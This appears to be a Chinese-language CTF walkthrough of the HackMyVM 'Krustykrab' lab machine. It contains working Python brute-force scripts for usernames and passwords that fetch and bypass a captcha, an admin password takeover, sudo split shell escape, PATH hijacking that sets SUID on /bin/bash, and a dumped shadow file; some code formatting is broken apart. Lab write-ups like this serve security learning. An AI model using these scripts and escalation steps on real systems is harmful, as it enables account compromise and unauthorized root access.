---
date: 2025-04-15T16:30:57+08:00
title : 'HackMyVM-Krustykrab'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -p- 192.168.31.215 -o nmapscan/ports --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-15 03:52 EDT
RTTVAR has grown to over 2.3 seconds, decreasing to 2.0
RTTVAR has grown to over 2.3 seconds, decreasing to 2.0
Nmap scan report for KrustyKrab (192.168.31.215)
Host is up (0.71s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:A3:BA:F0 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 51.58 seconds


~ » gobuster dir -u http://192.168.31.215/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip,txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.31.215/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              Mozilla/4.0 (compatible; MSIE 6.0b; Windows NT 4.0)
[+] Extensions:              txt,php,html,zip
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.html                (Status: 403) [Size: 279]
/.php                 (Status: 403) [Size: 279]
/index.html           (Status: 200) [Size: 11539]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/server-status        (Status: 403) [Size: 279]
===============================================================
Finished
===============================================================
```

看到一个路径   /finexo

```text
~ » gobuster dir -u http://192.168.31.215/finexo/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip,txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.31.215/finexo/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              Mozilla/5.0 (Windows; U; Windows NT 5.1; zh-CN; rv:1.9.1b4) Gecko/20090423 Firefox/3.5b4
[+] Extensions:              php,html,zip,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/images               (Status: 301) [Size: 324] [--> http://192.168.31.215/finexo/images/]
/index.html           (Status: 200) [Size: 27452]
/about.html           (Status: 200) [Size: 8932]
/login.php            (Status: 200) [Size: 4287]
/uploads              (Status: 301) [Size: 325] [--> http://192.168.31.215/finexo/uploads/]
/assets               (Status: 301) [Size: 324] [--> http://192.168.31.215/finexo/assets/]
/service.html         (Status: 200) [Size: 9992]
/css                  (Status: 301) [Size: 321] [--> http://192.168.31.215/finexo/css/]
/team.html            (Status: 200) [Size: 12244]
/test.php             (Status: 500) [Size: 0]
/js                   (Status: 301) [Size: 320] [--> http://192.168.31.215/finexo/js/]
/why.html             (Status: 200) [Size: 10553]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/config.php           (Status: 200) [Size: 0]
/fonts                (Status: 301) [Size: 323] [--> http://192.168.31.215/finexo/fonts/]
/dashboard            (Status: 301) [Size: 327] [--> http://192.168.31.215/finexo/dashboard/]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
Progress: 1102795 / 1102800 (100.00%)
===============================================================
Finished
===============================================================
```

登录页面，还有验证码

观察一下 bp 里面的包信息

这里有一个接口可以获得验证码的信息

用户名不对会直接报错，然后这里让 ai 写了个爆破，但是爆完了 10000 个都没出，换一个思路

```text
~/workspace » cat usernames.txt
SpongeBob
PatrickStar
Squidward
Sandy

username_brute.py
import requests
import time

class LoginBruteforcer:
    def __init__(self):
        self.base_url = " http://192.168.31.215/finexo"
        self.login_url = f"{self.base_url}/login.php"
        self.captcha_url = f"{self.base_url}/login.php?action=generateCaptcha"
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
            'Accept-Language': 'zh-CN,zh;q=0.9',
            'Referer': f'{self.base_url}/login.php',
        }
        self.session = requests.Session()
        self.session.headers.update(self.headers)

    def load_usernames(self, filename):
        with open(filename, 'r') as f:
            return [line.strip() for line in f if line.strip()]

    def get_captcha(self):
        try:
            resp = self.session.get(self.captcha_url, headers={'Accept': '*/*'})
            return resp.text.strip() if resp.status_code == 200 else None
        except Exception as e:
            print(f"Captcha fetch error: {str(e)}")
            return None

    def test_credentials(self, username, password="TEST"):
        captcha = self.get_captcha()
        if not captcha:
            return False, "Captcha failed"

        data = {
            'username': username,
            'password': password,
            'captcha': captcha
        }

        post_headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': self.base_url,
            'Upgrade-Insecure-Requests': '1',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
        }

        try:
            resp = self.session.post(self.login_url, data=data, headers=post_headers)
            if 'User doesn\'t exit' not in resp.text:
                return True, "Potential valid user"
            return False, "Invalid user"
        except Exception as e:
            return False, f"Request failed: {str(e)}"

    def run_bruteforce(self, user_file, delay=1):
        usernames = self.load_usernames(user_file)
        print(f"[*] Loaded {len(usernames)} usernames")

        for idx, username in enumerate(usernames, 1):
            status, msg = self.test_credentials(username)
            print(f"{idx}/{len(usernames)}: {username} - {msg}")

            if status:
                print(f"[!] Potential valid username found: {username}")
                # 取消注释以下行在找到第一个有效用户后停止
                # return

            time.sleep(delay)

if __name__ == "__main__":
    bruteforcer = LoginBruteforcer()

    # 配置参数
```

USER_FILE = "usernames.txt"  # 用户名字典文件

REQUEST_DELAY = 0.3  # 请求间隔（秒）

```text
    bruteforcer.run_bruteforce(USER_FILE, REQUEST_DELAY)

~/workspace » python3 username_brute.py
[*] Loaded 4 usernames
1/4: SpongeBob - Potential valid user
[!] Potential valid username found: SpongeBob
2/4: PatrickStar - Invalid user
3/4: Squidward - Invalid user
4/4: Sandy - Invalid user
```

然后爆破密码

```text
password_brute.py

import requests
import time

class PasswordBruteforcer:
    def __init__(self, target_user):
        self.base_url = "http://192.168.31.215/finexo"
        self.login_url = f"{self.base_url}/login.php"
        self.captcha_url = f"{self.base_url}/login.php?action=generateCaptcha"
        self.target_user = target_user
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
            'Accept-Language': 'zh-CN,zh;q=0.9',
            'Referer': f'{self.base_url}/login.php',
        }
        self.session = requests.Session()
        self.session.headers.update(self.headers)

    def load_passwords(self, filename):
        with open(filename, 'r', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]

    def refresh_session(self):
```

"""刷新会话防止会话过期"""

```text
        try:
```

self.session.get(f"{self.base_url}/logout.php")  # 如果存在注销端点

```text
        except:
```

self.session = requests.Session()  # 强制创建新会话

```text
        self.session.headers.update(self.headers)

    def get_captcha(self, retry=3):
```

"""带重试机制的验证码获取"""

```text
        for _ in range(retry):
            try:
                resp = self.session.get(self.captcha_url)
                if resp.status_code == 200 and len(resp.text) == 4:
                    return resp.text.strip()
```

print(f"[!] 无效验证码响应: {resp.text}")

```text
            except Exception as e:
```

print(f"验证码获取失败: {str(e)}")

```text
            time.sleep(1)
        return None

    def test_password(self, password):
        captcha = self.get_captcha()
        if not captcha:
```

return False, "验证码获取失败"

```text
        payload = {
            'username': self.target_user,
            'password': password,
            'captcha': captcha
        }

        try:
            resp = self.session.post(
                self.login_url,
                data=payload,
```

allow_redirects=False  # 禁止自动跳转以观察原始响应

```text
            )

            # 响应分析策略
```

if resp.status_code == 302:  # 存在重定向可能表示登录成功

return True, "可能的有效凭据 (302 重定向)"

```text
            elif 'Wrong Password' not in resp.text:
```

return True, "异常响应 (可能有效)"

return False, "密码错误"

```text
        except Exception as e:
```

return False, f"请求失败: {str(e)}"

```text
    def run_bruteforce(self, pass_file, delay=1.5, batch_size=10):
        passwords = self.load_passwords(pass_file)
```

print(f"[*] 加载 {len(passwords)} 个密码")

```text
        for idx, pwd in enumerate(passwords, 1):
            # 定期刷新会话
            if idx % batch_size == 0:
                self.refresh_session()

            status, msg = self.test_password(pwd)
            log = f"{idx:04d}/{len(passwords)}: {self.target_user}:{pwd} - {msg}"

            if status:
```

print(f"\n[!] 成功可能性: {log}")

return  # 取消注释以在首次命中后停止

```text
            else:
                print(f"\r{log}", end='', flush=True)

            time.sleep(delay)

if __name__ == "__main__":
    bruteforcer = PasswordBruteforcer(target_user="SpongeBob")

    # 配置参数
```

PASS_FILE = "/usr/share/wordlists/rockyou.txt"  # 密码字典文件

REQUEST_DELAY = 0.05    # 基础请求间隔

BATCH_SIZE = 15       # 每N次请求刷新会话

```text
    bruteforcer.run_bruteforce(
        pass_file=PASS_FILE,
        delay=REQUEST_DELAY,
        batch_size=BATCH_SIZE
    )
```

发现凭据:

```text
SpongeBob:squarepants
```

这里有一个上传点，但是我测试的这里没啥问题，会对文件强制转换后缀名

有一个修改密码的地方

可以看到这里 message 里面有一个人叫做 Administratro 看起来像管理员

尝试一下修改他的密码

成功用 p@ssw0rd 登录

这里多了一个命令执行点

弹shell

```text
(remote) www-data@KrustyKrab:/var/www/html/finexo/admin_dashborad$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@KrustyKrab:/var/www/html/finexo$ sudo -l
Matching Defaults entries for www-data on KrustyKrab:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on KrustyKrab:
    (KrustyKrab) NOPASSWD: /usr/bin/split

(remote) www-data@KrustyKrab:/var/www/html/finexo$ sudo -u KrustyKrab /usr/bin/split --filter=/bin/bash /dev/stdin
id
uid=1000(KrustyKrab) gid=1000(debian) groups=1000(debian),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),110(bluetooth),1002(krustygroup)

(remote) KrustyKrab@KrustyKrab:/home/KrustyKrab$ cat user.txt
dcc8b0c111c9fa1522c7abfac8d1864b

(remote) KrustyKrab@KrustyKrab:/home/KrustyKrab$ sudo -l
Matching Defaults entries for KrustyKrab on KrustyKrab:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User KrustyKrab may run the following commands on KrustyKrab:
    (spongebob) NOPASSWD: /usr/bin/ttteeesssttt
```

是个 elf，我们拿到本地解析一下

分析之后发现要按照这个顺序进行输入

成功获得 shell

```text
(remote) KrustyKrab@KrustyKrab:/home/KrustyKrab$ sudo -u spongebob /usr/bin/ttteeesssttt

Spongebob forgot how to make Krabby Patty, You need to help him!

Current shuffled recipe order:
A: Lettuce
B: Cheese
C: Bottom bun
D: Pickles
E: Ketchup
F: Top bun
G: Onion
H: Patty
I: Mustard
J: Tomato

Please enter the correct order using letters (e.g., ABCDEFGHIJ):
Enter 10 letters (A-J): CHABGJEIDF

Validation successful! Perfect Krabby Patty!

spongebob@KrustyKrab:/home/KrustyKrab$ id
uid=1001(spongebob) gid=1001(spongebob) groups=1001(spongebob),100(users),1002(krustygroup)

spongebob@KrustyKrab:~$ ls -la
total 56
drwx------ 3 spongebob spongebob  4096 Mar 30 00:15 .
drwxr-xr-x 6 root      root       4096 Mar 27 02:30 ..
lrwxrwxrwx 1 spongebob spongebob     9 Mar 30 00:15 .bash_history -> /dev/null
-rw-r--r-- 1 spongebob spongebob   220 Mar 26 20:14 .bash_logout
-rw-r--r-- 1 spongebob spongebob  3553 Mar 30 00:09 .bashrc
drwxr-xr-x 3 spongebob spongebob  4096 Mar 30 00:09 .local
-rw------- 1 spongebob spongebob   113 Mar 27 05:16 .mysql_history
-rw-r--r-- 1 spongebob spongebob   807 Mar 26 20:14 .profile
-rw-r--r-- 1 root      root         33 Mar 27 02:37 key1
-rw-r--r-- 1 root      root      19259 Mar 27 02:32 key2.jpeg
-rw-r--r-- 1 root      root         97 Mar 27 02:41 note.txt
spongebob@KrustyKrab:~$ cat note.txt

Squidward is waiting for you!!!!

password is md5($key1$key2).

It's not so hard as you think.

spongebob@KrustyKrab:~$ grep sh /etc/passwd
root:x:0:0:root:/root:/bin/bash
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
KrustyKrab:x:1000:1000:KrustyKrab,,,:/home/KrustyKrab:/bin/bash
spongebob:x:1001:1001:,,,:/home/spongebob:/bin/bash
Squidward:x:1002:1003::/home/Squidward:/bin/sh
```

还有用户

```text
spongebob@KrustyKrab:~$ cat key1
e1964798cfe86e914af895f8d0291812
spongebob@KrustyKrab:~$ md5sum key2.jpeg
5e1d0c1a168dc2d70004c2b00ba314ae  key2.jpeg
spongebob@KrustyKrab:~$ echo -n 'e1964798cfe86e914af895f8d02918125e1d0c1a168dc2d70004c2b00ba314ae' | md5sum
7ac254848d6e4556b73398dde2e4ef82  -

spongebob@KrustyKrab:~$ su Squidward
Password:7ac254848d6e4556b73398dde2e4ef82
Squidward@KrustyKrab:~$ id
uid=1002(Squidward) gid=1003(Squidward) groups=1003(Squidward)

Squidward@KrustyKrab:~$ ls -la
total 40
drwx------ 3 Squidward Squidward  4096 Mar 30 00:19 .
drwxr-xr-x 6 root      root       4096 Mar 27 02:30 ..
lrwxrwxrwx 1 Squidward Squidward     9 Mar 30 00:19 .bash_history -> /dev/null
-rw-r--r-- 1 Squidward Squidward   220 Apr 23  2023 .bash_logout
-rw-r--r-- 1 Squidward Squidward  3526 Apr 23  2023 .bashrc
-rwsr-xr-x 1 root      root      16056 Mar 27 05:12 laststep
drwxr-xr-x 3 Squidward Squidward  4096 Mar 27 08:17 .local
-rw-r--r-- 1 Squidward Squidward   807 Apr 23  2023 .profile

Squidward@KrustyKrab:~$ ./laststep
root:$y$j9T$xm9zjJdLydmP9yMp9Nj3C0$RK1zpq.FysZjb30c5IUWzUi.BWYvIUsygxhgsyvyzO3:20174:0:99999:7:::
daemon:*:19549:0:99999:7:::
bin:*:19549:0:99999:7:::
sys:*:19549:0:99999:7:::
sync:*:19549:0:99999:7:::
games:*:19549:0:99999:7:::
man:*:19549:0:99999:7:::
lp:*:19549:0:99999:7:::
mail:*:19549:0:99999:7:::
news:*:19549:0:99999:7:::
uucp:*:19549:0:99999:7:::
proxy:*:19549:0:99999:7:::
www-data:*:19549:0:99999:7:::
backup:*:19549:0:99999:7:::
list:*:19549:0:99999:7:::
irc:*:19549:0:99999:7:::
_apt:*:19549:0:99999:7:::
nobody:*:19549:0:99999:7:::
systemd-network:!*:19549::::::
systemd-timesync:!*:19549::::::
messagebus:!:19549::::::
avahi-autoipd:!:19549::::::
sshd:!:19549::::::
mysql:!:20171::::::
KrustyKrab:$y$j9T$v3iavPLpYl5ezsR4pMSjc0$bPxk2s3wxGrhgv4PpFbYVP9sy4ERDnAzf14Ud.p1Iq4:20174:0:99999:7:::
spongebob:$y$j9T$QMeIdDraDWE0L5C65y6SN1$JqifleH2vWxsHdW.1eZHTLEhqluSDP7RKOPhKdpGip8:20174:0:99999:7:::
Squidward:$y$j9T$G4aYhd9T1rT4dzeu06RZZ1$mbjej1b0wgbrF.KlZrP6WafH5tI9ssL8ztqEDDC2tD7:20174:0:99999:7:::
Debian-exim:!:20174::::::
```

执行之后出现 shadow

破解不了

```text
(remote) Squidward@KrustyKrab:/home/Squidward$ strings laststep
/lib64/ld-linux-x86-64.so.2
setgid
setuid
system
__libc_start_main
__cxa_finalize
libc.so.6
GLIBC_2.2.5
GLIBC_2.34
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
PTE1
u+UH
cat /etc/shadow
;*3$"
GCC: (Debian 12.2.0-14) 12.2.0
...
```

路径劫持

```text
(remote) Squidward@KrustyKrab:/home/Squidward$ echo 'chmod +s /bin/bash' > cat
(remote) Squidward@KrustyKrab:/home/Squidward$ chmod +x cat
(remote) Squidward@KrustyKrab:/home/Squidward$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
(remote) Squidward@KrustyKrab:/home/Squidward$ export PATH=/home/Squidward:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
(remote) Squidward@KrustyKrab:/home/Squidward$ ./laststep
(remote) Squidward@KrustyKrab:/home/Squidward$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1265648 Apr 23  2023 /bin/bash
(remote) root@KrustyKrab:/root# id
uid=1002(Squidward) gid=1003(Squidward) euid=0(root) egid=0(root) groups=0(root),1003(Squidward)
(remote) root@KrustyKrab:/root# /bin/cat root.txt
efe397e3897f0c19ef0150c2b69046a3
```
